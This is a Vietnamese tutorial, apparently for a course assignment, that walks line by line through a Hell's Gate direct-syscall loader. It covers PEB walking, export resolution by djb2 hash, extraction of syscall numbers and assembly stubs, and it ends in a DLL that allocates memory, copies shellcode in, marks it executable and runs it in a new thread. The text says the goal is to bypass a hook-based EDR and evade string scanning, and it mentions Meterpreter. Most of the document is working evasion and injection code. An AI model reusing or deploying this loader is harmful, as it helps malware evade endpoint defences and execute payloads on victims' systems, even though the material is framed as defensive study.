# GIẢI THÍCH CHI TIẾT: TỪ GetVxTableEntry TRỞ VỀ SAU

---

## 1. HÀM GetVxTableEntry — TÌM HÀM + TRÍCH SSN

### 1.1 Mục đích

Hàm này làm 2 việc:
1. Duyệt Export Address Table (EAT) của ntdll.dll, hash từng tên hàm bằng djb2, so khớp với hash mục tiêu
2. Khi tìm thấy → đọc opcode tại địa chỉ hàm → trích ra SSN (System Service Number)

### 1.2 Code + giải thích từng dòng

```cpp
BOOL GetVxTableEntry(PVOID pModuleBase, PIMAGE_EXPORT_DIRECTORY pImageExportDirectory, PVX_TABLE_ENTRY pVxTableEntry) {
```

**Tham số:**
| Tham số | Type | Từ đâu ra | Ý nghĩa |
|---------|------|-----------|---------|
| `pModuleBase` | `PVOID` | `pLdrDataEntry->DllBase` (bước 2 - PEB traversal) | Địa chỉ base của ntdll.dll trong memory |
| `pImageExportDirectory` | `PIMAGE_EXPORT_DIRECTORY` | `GetImageExportDirectory()` trả về (bước 3) | Con trỏ tới Export Directory của ntdll |
| `pVxTableEntry` | `PVX_TABLE_ENTRY` | `&Table.NtAllocateVirtualMemory` (bước 5) | Entry cần điền — đã có `dwHash`, cần tìm `pAddress` và `wSystemCall` |

**Return:** `BOOL` — `TRUE` = thành công, `FALSE` = thất bại

```cpp
    PDWORD pdwAddressOfFunctions = (PDWORD)((PBYTE)pModuleBase + pImageExportDirectory->AddressOfFunctions);
```

- `pImageExportDirectory->AddressOfFunctions` = **RVA** (offset tương đối) trỏ tới mảng địa chỉ các hàm export
- `(PBYTE)pModuleBase + RVA` = **địa chỉ thật** trong memory (base + offset)
- `(PDWORD)` = cast thành `DWORD*` vì mỗi phần tử trong mảng là 1 DWORD (4 bytes) chứa RVA của hàm
- Kết quả: `pdwAddressOfFunctions[i]` = RVA của hàm export thứ i

```cpp
    PDWORD pdwAddressOfNames = (PDWORD)((PBYTE)pModuleBase + pImageExportDirectory->AddressOfNames);
```

- Tương tự, mảng RVA trỏ tới **tên** các hàm export
- `pdwAddressOfNames[i]` = RVA trỏ tới chuỗi tên hàm thứ i (ví dụ "NtAllocateVirtualMemory")

```cpp
    PWORD pwAddressOfNameOrdinals = (PWORD)((PBYTE)pModuleBase + pImageExportDirectory->AddressOfNameOrdinals);
```

- Mảng **ordinal** — mỗi phần tử là `WORD` (2 bytes)
- `pwAddressOfNameOrdinals[i]` = **index** để tra vào `pdwAddressOfFunctions`
- Đây là cầu nối giữa tên hàm và địa chỉ hàm

**3 mảng hoạt động cùng nhau:**

```
Muốn tìm hàm "NtAllocateVirtualMemory":

pdwAddressOfNames[0] → "NtAccessCheck"
pdwAddressOfNames[1] → "NtAccessCheckAndAuditAlarm"
...
pdwAddressOfNames[42] → "NtAllocateVirtualMemory"   ← tìm thấy tại cx = 42

pwAddressOfNameOrdinals[42] → 0x0018                 ← ordinal = 0x18 = 24

pdwAddressOfFunctions[24] → 0x000A1234 (RVA)         ← RVA của hàm

pModuleBase + 0x000A1234 → 0x00007FFE1234 ...        ← địa chỉ thật
```

```cpp
    for (WORD cx = 0; cx < pImageExportDirectory->NumberOfNames; cx++) {
```

- `NumberOfNames` = tổng số hàm có tên được export (ntdll có hàng ngàn)
- `cx` = biến loop, kiểu `WORD` (tài liệu gốc đặt tên `cx`)
- Duyệt qua TẤT CẢ tên hàm export

```cpp
        PCHAR pczFunctionName = (PCHAR)((PBYTE)pModuleBase + pdwAddressOfNames[cx]);
```

- `pdwAddressOfNames[cx]` = RVA trỏ tới chuỗi tên hàm
- `pModuleBase + RVA` = địa chỉ thật của chuỗi tên
- `(PCHAR)` = cast thành `char*` vì tên hàm là null-terminated string
- Ví dụ: `pczFunctionName` = "NtAllocateVirtualMemory"

```cpp
        PVOID pFunctionAddress = (PBYTE)pModuleBase + pdwAddressOfFunctions[pwAddressOfNameOrdinals[cx]];
```

- `pwAddressOfNameOrdinals[cx]` = lấy ordinal tương ứng với tên hàm thứ `cx`
- `pdwAddressOfFunctions[ordinal]` = lấy RVA của hàm bằng ordinal
- `pModuleBase + RVA` = **địa chỉ thật** của hàm trong memory
- Đây là nơi CPU sẽ nhảy tới khi gọi hàm này

```cpp
        if (djb2((PBYTE)pczFunctionName) == pVxTableEntry->dwHash) {
```

- `djb2((PBYTE)pczFunctionName)` = hash tên hàm hiện tại (ví dụ hash("NtAllocateVirtualMemory"))
- `pVxTableEntry->dwHash` = hash mục tiêu (đã gán trước ở bước 5, ví dụ `0xf5bd373480a6b89b`)
- So sánh 2 hash → nếu bằng nhau = **tìm thấy hàm cần tìm**
- Dùng hash thay vì `strcmp("NtAllocateVirtualMemory")` để tránh EDR scan string

```cpp
            pVxTableEntry->pAddress = pFunctionAddress;
```

- Lưu địa chỉ hàm vào entry (dùng sau này nếu cần, nhưng chủ yếu cần SSN)

```cpp
            // MOV EAX
            if (*((PBYTE)pFunctionAddress + 3) == 0xb8) {
```

**ĐÂY LÀ PHẦN QUAN TRỌNG NHẤT — Trích SSN:**

Mỗi hàm Nt* trong ntdll.dll có cấu trúc (syscall stub) như sau:

```
Offset  Bytes           Assembly              Ý nghĩa
──────  ──────────────  ────────────────────  ──────────────────
+0      4C 8B D1        mov r10, rcx          Copy param 1 vào R10
+3      B8 xx xx 00 00  mov eax, <SSN>        Nạp SSN vào EAX
+8      ...             test/jne/syscall/ret  Phần còn lại
```

- `+3` = byte thứ 4 (tính từ 0)
- `0xB8` = opcode của lệnh `mov eax, imm32` (nạp giá trị 32-bit vào EAX)
- Nếu byte tại offset+3 là `0xB8` → hàm **CHƯA bị hook** (cấu trúc nguyên vẹn)
- Nếu KHÔNG phải `0xB8` → EDR đã ghi đè opcode (thường là `0xE9` = JMP) → hàm **ĐÃ BỊ HOOK**

```cpp
                BYTE high = *((PBYTE)pFunctionAddress + 5);
                BYTE low  = *((PBYTE)pFunctionAddress + 4);
```

- Sau `0xB8` là 4 bytes chứa SSN (little-endian 32-bit)
- `offset+4` = byte **thấp** (low byte) của SSN
- `offset+5` = byte **cao** (high byte) của SSN
- SSN chỉ dùng 2 bytes (WORD = 16-bit), 2 bytes còn lại luôn = 0x00

**Ví dụ cụ thể:**

```
Memory tại NtAllocateVirtualMemory:

Offset: +0   +1   +2   +3   +4   +5   +6   +7
Bytes:  4C   8B   D1   B8   18   00   00   00
                       ──   ──   ──
                       mov  eax, 0x0018
                            │    │
                            low  high
                            =18  =00
```

```cpp
                pVxTableEntry->wSystemCall = (high << 8) | low;
```

- `high << 8` = shift high byte sang trái 8 bit (ví dụ `0x00 << 8 = 0x0000`)
- `| low` = OR với low byte (ví dụ `0x0000 | 0x18 = 0x0018`)
- Kết quả: `wSystemCall = 0x0018 = 24` = SSN của NtAllocateVirtualMemory
- Đây là con số mà CPU kernel dùng để biết gọi service nào

**Tại sao `(high << 8) | low` mà không đọc WORD trực tiếp?**
- Vì cần đảm bảo đúng thứ tự byte (little-endian)
- Thực tế đọc `*(PWORD)(pFunctionAddress + 4)` cũng cho kết quả giống trên x86/x64 (đều little-endian), nhưng cách tài liệu viết rõ ràng hơn

```cpp
                break;
```

- Tìm thấy + trích SSN xong → thoát vòng lặp

```cpp
            }
        }
    }

    return TRUE;
}
```

- `return TRUE` sau vòng lặp — hàm luôn return TRUE
- Lưu ý: nếu không tìm thấy hash match, hoặc tìm thấy nhưng bị hook (byte +3 ≠ 0xB8), `wSystemCall` vẫn = 0 (giá trị init), và syscall sẽ gọi nhầm service → crash hoặc behavior sai

### 1.3 Tóm tắt flow

```
GetVxTableEntry được gọi:
  Input: dwHash = 0xf5bd373480a6b89b (NtAllocateVirtualMemory)
         pAddress = ???, wSystemCall = ???
                            │
                            ▼
  Duyệt qua ~2000 exported functions trong ntdll
  cx = 0: hash("NtAccessCheck") = 0x1234... ≠ 0xf5bd... → tiếp
  cx = 1: hash("NtAccessCheckAnd...") = 0x5678... ≠ 0xf5bd... → tiếp
  ...
  cx = 42: hash("NtAllocateVirtualMemory") = 0xf5bd... == 0xf5bd... → MATCH!
                            │
                            ▼
  Lưu pAddress = địa chỉ hàm trong ntdll
  Check byte tại offset+3: 0xB8? → YES (chưa bị hook)
  Đọc SSN: low = 0x18, high = 0x00
  wSystemCall = 0x0018
                            │
                            ▼
  Output: pAddress = 0x7FFE..., wSystemCall = 0x0018
  BREAK → return TRUE
```

---

## 2. HÀM djb2 — HASH ALGORITHM

### 2.1 Code + giải thích

```cpp
DWORD64 djb2(PBYTE str) {
    DWORD64 dwHash = 0x7734773477347734;
```

- `DWORD64` = `unsigned long long` = 8 bytes = 64-bit
- `0x7734773477347734` = **seed value** (giá trị khởi tạo) — tài liệu gốc chọn giá trị này
- Seed khác → hash output khác → EDR không thể dùng 1 bộ hash cố định để detect

```cpp
    for (SIZE_T i = 0; str[i] != '\0'; i++) {
```

- Duyệt từng ký tự cho đến null terminator (`'\0'`)
- `SIZE_T` = `unsigned __int64` trên x64

```cpp
        dwHash = ((dwHash << 0x05) + dwHash) + str[i];
```

Phân tích:
- `dwHash << 0x05` = shift left 5 bit = `dwHash * 32`
- `(dwHash * 32) + dwHash` = `dwHash * 33`
- `+ str[i]` = cộng thêm giá trị ASCII của ký tự hiện tại

Nên công thức thực tế là: **hash = hash × 33 + character**

```
Ví dụ hash chuỗi "Nt":
  Bắt đầu: hash = 0x7734773477347734
  Ký tự 'N' (ASCII 78):
    hash = hash * 33 + 78 = ...
  Ký tự 't' (ASCII 116):
    hash = hash * 33 + 116 = ...
  → Kết quả: 1 số 64-bit gần như unique
```

```cpp
    }
    return dwHash;
}
```

### 2.2 Tại sao dùng hash thay vì strcmp?

```
KHÔNG dùng hash:
  if (strcmp(pczFunctionName, "NtAllocateVirtualMemory") == 0)
  → Chuỗi "NtAllocateVirtualMemory" nằm trong binary
  → EDR scan binary → thấy string này → biết malware muốn gọi hàm gì → FLAG!

Dùng hash:
  if (djb2(pczFunctionName) == 0xf5bd373480a6b89b)
  → Binary chỉ chứa số hex 0xf5bd...
  → EDR không biết số này tương ứng với hàm nào (trừ khi EDR cũng có bảng hash)
```

---

## 3. ASSEMBLY STUBS — hellsgate.asm

### 3.1 Phần .data

```asm
.data
    wSystemCall DWORD 0h
```

- `.data` = section chứa biến global (đọc/ghi được)
- `wSystemCall` = biến kiểu DWORD (4 bytes), giá trị ban đầu = 0
- Đây là biến **chia sẻ** giữa `HellsGate` và `HellDescent`
- `HellsGate` ghi SSN vào đây → `HellDescent` đọc từ đây

### 3.2 HellsGate — Lưu SSN

```asm
HellsGate PROC
    mov wSystemCall, 0h
    mov wSystemCall, ecx
    ret
HellsGate ENDP
```

**Dòng 1: `mov wSystemCall, 0h`**
- Reset biến về 0
- Phòng trường hợp lỗi — nếu không set SSN mới thì syscall sẽ gọi service 0 (thường là NtWaitForSingleObject hoặc crash)

**Dòng 2: `mov wSystemCall, ecx`**
- Windows x64 calling convention: tham số 1 nằm ở thanh ghi **RCX**
- `ecx` = 32-bit thấp của RCX = đủ cho SSN (SSN chỉ 16-bit)
- Prototype C++: `HellsGate(WORD wSystemCall)` → compiler truyền giá trị qua RCX
- Ví dụ: `HellsGate(0x0018)` → RCX = 0x18 → `wSystemCall = 0x18`

**Dòng 3: `ret`**
- Return về caller (code C++)

### 3.3 HellDescent — Thực thi syscall

```asm
HellDescent PROC
    mov r10, rcx
    mov eax, wSystemCall
    syscall
    ret
HellDescent ENDP
```

**Dòng 1: `mov r10, rcx`**
- Tham số 1 của HellDescent nằm ở RCX (Windows x64 ABI)
- Nhưng lệnh `syscall` sẽ **phá hủy RCX** (CPU dùng RCX để lưu return address)
- Nên Windows convention quy định: trước syscall, copy param 1 từ RCX → R10
- Kernel đọc param 1 từ **R10** (không phải RCX)

**Ví dụ với NtAllocateVirtualMemory:**
```
HellDescent(hProcess, &pBaseAddress, 0, &sRegionSize, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE)
            ↓          ↓             ↓   ↓             ↓                       ↓
            RCX        RDX           R8   R9            [stack+0x28]            [stack+0x30]

mov r10, rcx → R10 = hProcess (vì syscall sẽ phá RCX)
```

**Dòng 2: `mov eax, wSystemCall`**
- Load SSN từ biến global vào EAX
- Kernel dùng EAX để xác định gọi service nào
- Ví dụ: EAX = 0x18 → kernel gọi NtAllocateVirtualMemory

**Dòng 3: `syscall`**
- Instruction đặc biệt của CPU (chỉ có trên x64)
- Chuyển CPU từ **Ring 3** (user mode) → **Ring 0** (kernel mode)
- CPU tự động:
  1. Lưu RIP (return address) → RCX (đó là lý do RCX bị phá)
  2. Lưu RFLAGS → R11
  3. Load RIP mới từ MSR (nhảy vào kernel dispatcher)
  4. Kernel đọc EAX → dispatch tới service tương ứng

**Dòng 4: `ret`**
- Sau khi kernel xử lý xong → trở về user mode → chạy tiếp từ đây
- Kết quả (NTSTATUS) nằm ở RAX → return về code C++

### 3.4 Flow hoàn chỉnh

```
C++ code                          ASM code                    Kernel
─────────────────────────────     ──────────────────────────  ──────────────
HellsGate(0x0018);           →   wSystemCall = 0x0018
                                                            
HellDescent(hProc, &pAddr,   →   R10 = hProc (from RCX)
  0, &sSize,                     EAX = 0x0018
  MEM_COMMIT|MEM_RESERVE,        syscall ──────────────────→ Dispatch EAX=0x18
  PAGE_READWRITE);                                           → NtAllocateVirtualMemory
                                  ret ←────────────────────── Return NTSTATUS
                                                            
status = RAX (NTSTATUS)
```

---

## 4. PAYLOAD — SHELLCODE INJECTION

### 4.1 Tổng quan 5 bước

```
Bước 1: NtAllocateVirtualMemory   → Cấp phát vùng nhớ RW (Read+Write)
Bước 2: memcpy                    → Copy shellcode vào vùng nhớ
Bước 3: NtProtectVirtualMemory    → Đổi quyền RW → RX (Read+Execute)
Bước 4: NtCreateThreadEx          → Tạo thread chạy tại địa chỉ shellcode
Bước 5: NtWaitForSingleObject     → Đợi thread chạy xong
```

### 4.2 Bước 1: NtAllocateVirtualMemory

```cpp
    PVOID pBaseAddress = NULL;
    SIZE_T sRegionSize = sShellcodeSize;
```

- `pBaseAddress = NULL` → nói kernel "tự chọn địa chỉ, tôi không quan tâm ở đâu"
- `sRegionSize` = kích thước cần cấp phát = kích thước shellcode
- Cả 2 là **con trỏ** khi truyền vào (kernel sẽ ghi kết quả vào đây)

```cpp
    HellsGate(pVxTable->NtAllocateVirtualMemory.wSystemCall);
    status = HellDescent(
        (HANDLE)-1,
        &pBaseAddress,
        0,
        &sRegionSize,
        MEM_COMMIT | MEM_RESERVE,
        PAGE_READWRITE
    );
```

**Tham số NtAllocateVirtualMemory:**
| # | Giá trị | Thanh ghi | Ý nghĩa |
|---|---------|-----------|---------|
| 1 | `(HANDLE)-1` | RCX→R10 | ProcessHandle = -1 = process hiện tại. Giống `GetCurrentProcess()` nhưng không cần gọi API |
| 2 | `&pBaseAddress` | RDX | Con trỏ tới biến chứa địa chỉ. Vào: NULL (tự chọn). Ra: kernel ghi địa chỉ đã cấp phát |
| 3 | `0` | R8 | ZeroBits = 0 (không giới hạn vùng địa chỉ) |
| 4 | `&sRegionSize` | R9 | Con trỏ tới size. Kernel có thể round up (ví dụ 500 → 4096 vì page alignment) |
| 5 | `MEM_COMMIT \| MEM_RESERVE` | Stack | Cấp phát thật (commit) + đặt chỗ (reserve) |
| 6 | `PAGE_READWRITE` | Stack | Quyền: đọc + ghi (CHƯA cho execute) |

```cpp
    if (status != 0) return FALSE;
```

- `NTSTATUS = 0` nghĩa là `STATUS_SUCCESS`
- Khác 0 = lỗi → thoát

**Sau bước 1:** `pBaseAddress` giờ chứa địa chỉ vùng nhớ mới (ví dụ `0x000001A0B0C0D000`)

### 4.3 Bước 2: memcpy

```cpp
    memcpy(pBaseAddress, shellcode, sShellcodeSize);
```

- Copy shellcode bytes từ mảng `shellcode[]` → vùng nhớ vừa cấp phát
- `memcpy` không phải Nt* function nên không cần direct syscall
- EDR thường không hook `memcpy` (nó chỉ copy bytes, không có gì nguy hiểm)
- Vùng nhớ có quyền WRITE nên copy được

### 4.4 Bước 3: NtProtectVirtualMemory

```cpp
    ULONG ulOldProtect = 0;

    HellsGate(pVxTable->NtProtectVirtualMemory.wSystemCall);
    status = HellDescent(
        (HANDLE)-1,
        &pBaseAddress,
        &sRegionSize,
        PAGE_EXECUTE_READ,
        &ulOldProtect
    );
```

**Tại sao cần bước này?**
- Vùng nhớ hiện tại là RW (Read+Write) — CPU **từ chối execute** code ở đây (DEP / NX bit)
- Phải đổi thành RX (Read+Execute) thì CPU mới chạy shellcode được
- Bỏ Write vì không cần ghi nữa (shellcode đã copy xong)

**Tham số:**
| # | Giá trị | Ý nghĩa |
|---|---------|---------|
| 1 | `(HANDLE)-1` | Process hiện tại |
| 2 | `&pBaseAddress` | Địa chỉ vùng nhớ cần đổi quyền |
| 3 | `&sRegionSize` | Kích thước |
| 4 | `PAGE_EXECUTE_READ` | Quyền mới: đọc + execute |
| 5 | `&ulOldProtect` | Output: quyền cũ (PAGE_READWRITE) — Windows bắt buộc phải nhận |

**Đây chính là chỗ MalDevEdr hook!** Code gốc hook `NtProtectVirtualMemory` và kiểm tra:
- Nếu `NewProtect` = `PAGE_EXECUTE_READWRITE` → terminate process
- Nếu `NewProtect` = `PAGE_EXECUTE_READ` → dump memory rồi cho tiếp

Nhưng vì ta dùng **direct syscall** → không đi qua ntdll.dll → hook của MalDevEdr không bắt được!

### 4.5 Bước 4: NtCreateThreadEx

```cpp
    HANDLE hThread = NULL;

    HellsGate(pVxTable->NtCreateThreadEx.wSystemCall);
    status = HellDescent(
        &hThread,            // Output: handle của thread mới
        THREAD_ALL_ACCESS,   // Quyền truy cập thread
        NULL,                // ObjectAttributes (không cần)
        (HANDLE)-1,          // Process hiện tại
        pBaseAddress,         // StartRoutine = ĐỊA CHỈ SHELLCODE
        NULL,                // Argument truyền cho thread (không cần)
        FALSE,               // CreateFlags = 0 = start ngay
        0,                   // ZeroBits
        0,                   // StackSize (0 = default ~1MB)
        0,                   // MaximumStackSize
        NULL                 // AttributeList
    );
```

**Quan trọng:** `pBaseAddress` = tham số thứ 5 = `StartRoutine`
- Đây là địa chỉ mà thread mới sẽ nhảy tới và bắt đầu chạy
- `pBaseAddress` chính là vùng nhớ chứa shellcode
- → Thread mới sẽ **chạy shellcode**

**11 tham số** — nhiều hơn NtAllocateVirtualMemory vì NtCreateThreadEx phức tạp hơn:
- 4 tham số đầu truyền qua thanh ghi (RCX, RDX, R8, R9)
- 7 tham số còn lại truyền qua **stack** (assembly tự xử lý)

### 4.6 Bước 5: NtWaitForSingleObject

```cpp
    HellsGate(pVxTable->NtWaitForSingleObject.wSystemCall);
    status = HellDescent(
        hThread,             // Handle cần đợi = thread vừa tạo
        FALSE,               // Alertable = FALSE (không bị interrupt bởi APC)
        NULL                 // Timeout = NULL = đợi vô hạn (INFINITE)
    );
```

- Đợi cho thread chạy shellcode xong
- Nếu không đợi → process có thể exit trước khi shellcode kịp chạy → Meterpreter không kết nối được
- `NULL` timeout = đợi mãi cho đến khi thread kết thúc

---

## 5. DLLMAIN — ENTRY POINT

### 5.1 InitializeHellsGate

```cpp
DWORD WINAPI InitializeHellsGate(LPVOID lpParam) {
```

- `DWORD WINAPI ... (LPVOID)` = signature chuẩn cho `CreateThread` callback
- `WINAPI` = `__stdcall` calling convention

```cpp
    PTEB pCurrentTeb = RtlGetThreadEnvironmentBlock();
    PPEB pCurrentPeb = pCurrentTeb->ProcessEnvironmentBlock;
    if (!pCurrentPeb || !pCurrentTeb || pCurrentPeb->OSMajorVersion != 0xA) {
        return 0x1;
    }
```

- Lấy PEB qua TEB (giải thích ở phần trước rồi)
- `OSMajorVersion != 0xA` → check Windows 10+ (major version 10 = 0xA)
- Nếu không phải Windows 10/11 → thoát (vì SSN có thể khác)

```cpp
    PLDR_DATA_TABLE_ENTRY pLdrDataEntry = (PLDR_DATA_TABLE_ENTRY)((PBYTE)pCurrentPeb->Ldr->InMemoryOrderModuleList.Flink->Flink - 0x10);
```

**Dòng này cần giải thích kỹ:**

```
InMemoryOrderModuleList là doubly-linked list:

HEAD ←→ [.exe entry] ←→ [ntdll entry] ←→ [kernel32 entry] ←→ ...
 │          │                 │
 │       Flink              Flink→Flink (= Flink của entry thứ 2)
 │
 Flink (= entry thứ 1)

Flink→Flink = con trỏ tới InMemoryOrderLinks của ntdll entry
```

- `Flink` = entry đầu tiên (chính EXE)
- `Flink->Flink` = entry thứ 2 = **ntdll.dll**
- Nhưng `Flink` trỏ tới **field `InMemoryOrderLinks`** bên trong struct, KHÔNG phải đầu struct
- `- 0x10` = trừ 16 bytes để lùi về **đầu struct** `LDR_DATA_TABLE_ENTRY`
- Vì `InMemoryOrderLinks` nằm ở offset 0x10 (16 bytes) trong struct

Đây giống `CONTAINING_RECORD` macro nhưng viết thủ công:
```
CONTAINING_RECORD(Flink->Flink, LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks)
= (LDR_DATA_TABLE_ENTRY*)((PBYTE)(Flink->Flink) - offsetof(LDR_DATA_TABLE_ENTRY, InMemoryOrderLinks))
= (LDR_DATA_TABLE_ENTRY*)((PBYTE)(Flink->Flink) - 0x10)
```

```cpp
    PIMAGE_EXPORT_DIRECTORY pImageExportDirectory = NULL;
    if (!GetImageExportDirectory(pLdrDataEntry->DllBase, &pImageExportDirectory) || pImageExportDirectory == NULL) {
        return 0x01;
    }
```

- `pLdrDataEntry->DllBase` = base address của ntdll.dll
- Parse PE header → lấy Export Directory
- Kiểm tra kết quả hợp lệ

```cpp
    VX_TABLE Table = { 0 };

    Table.NtAllocateVirtualMemory.dwHash  = 0xf5bd373480a6b89b;
    Table.NtProtectVirtualMemory.dwHash   = 0x858bcb1046fb6a37;
    Table.NtCreateThreadEx.dwHash          = 0x64dc7db288c5015f;
    Table.NtWaitForSingleObject.dwHash     = 0xc6a2fa174e551bcb;
```

- `{ 0 }` = zero-initialize toàn bộ struct (tất cả fields = 0)
- Gán hash values từ tài liệu (đã tính sẵn bằng djb2)
- Thứ tự gán: tài liệu gốc gán NtAllocateVirtualMemory → NtCreateThreadEx → NtProtectVirtualMemory → NtWaitForSingleObject

```cpp
    GetVxTableEntry(pLdrDataEntry->DllBase, pImageExportDirectory, &Table.NtAllocateVirtualMemory);
    GetVxTableEntry(pLdrDataEntry->DllBase, pImageExportDirectory, &Table.NtCreateThreadEx);
    GetVxTableEntry(pLdrDataEntry->DllBase, pImageExportDirectory, &Table.NtProtectVirtualMemory);
    GetVxTableEntry(pLdrDataEntry->DllBase, pImageExportDirectory, &Table.NtWaitForSingleObject);
```

- Gọi GetVxTableEntry 4 lần — mỗi lần resolve 1 hàm
- Mỗi lần: duyệt EAT → tìm hash match → trích SSN → lưu vào entry

```cpp
    Payload(&Table);
    return 0x00;
}
```

- Truyền bảng VX_TABLE (đã có đủ SSN) cho Payload
- Payload thực thi shellcode bằng direct syscall

### 5.2 DllMain

```cpp
BOOL APIENTRY DllMain(HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call) {
    case DLL_PROCESS_ATTACH:
        CreateThread(NULL, 0, InitializeHellsGate, NULL, 0, NULL);
        break;
    case DLL_PROCESS_DETACH:
        break;
    }
    return TRUE;
}
```

- Khi DLL được load vào process → `DLL_PROCESS_ATTACH`
- Tạo thread mới chạy `InitializeHellsGate`
- **Tại sao tạo thread mới?** Vì `DllMain` có **loader lock** — nếu làm việc nặng trong DllMain sẽ deadlock. Tạo thread riêng để tránh.
- `DLL_PROCESS_DETACH`: không cần cleanup vì không dùng MinHook (không có gì cần unhook)

---

## 6. SO SÁNH VỚI CODE GỐC MALDEVEDR

### Code gốc (hook.cpp dùng MinHook):

```
DllMain → CreateThread → InstallTheHookviaMinHook()
  → GetModuleHandleA("ntdll.dll")        ← Gọi API — có thể bị monitor
  → GetProcAddress(ntdll, "NtProtect...") ← Gọi API — có string
  → MH_Initialize()                      ← Library ngoài
  → MH_CreateHook(target, hooked, &orig) ← Chỉ hook 1 hàm
  → MH_EnableHook(target)                ← Bật hook

Khi app gọi NtProtectVirtualMemory:
  → Nhảy vào Hooked_NtProtectVirtualMemory
  → Check PAGE_EXECUTE_READWRITE → chặn
  → Check PAGE_EXECUTE_READ → dump + tiếp
```

### Code mới (HellsGate):

```
DllMain → CreateThread → InitializeHellsGate()
  → PEB → Ldr → Flink→Flink - 0x10      ← Không gọi API nào
  → Parse PE → EAT → djb2 hash match     ← Không gọi API nào
  → Đọc opcode → trích SSN               ← Không gọi API nào
  → HellsGate(SSN) + HellDescent(...)    ← Direct syscall

EDR hook ở ntdll:
  → Malware KHÔNG đi qua ntdll → hook không tác dụng
  → EDR không phát hiện được syscall
```

### Điều cốt lõi:
Code gốc MalDevEdr **hook ntdll** để bắt malware. HellsGate **bypass ntdll** hoàn toàn → hook vô dụng. Đó là lý do assignment yêu cầu "improve" — chứng minh MinHook EDR có thể bị bypass.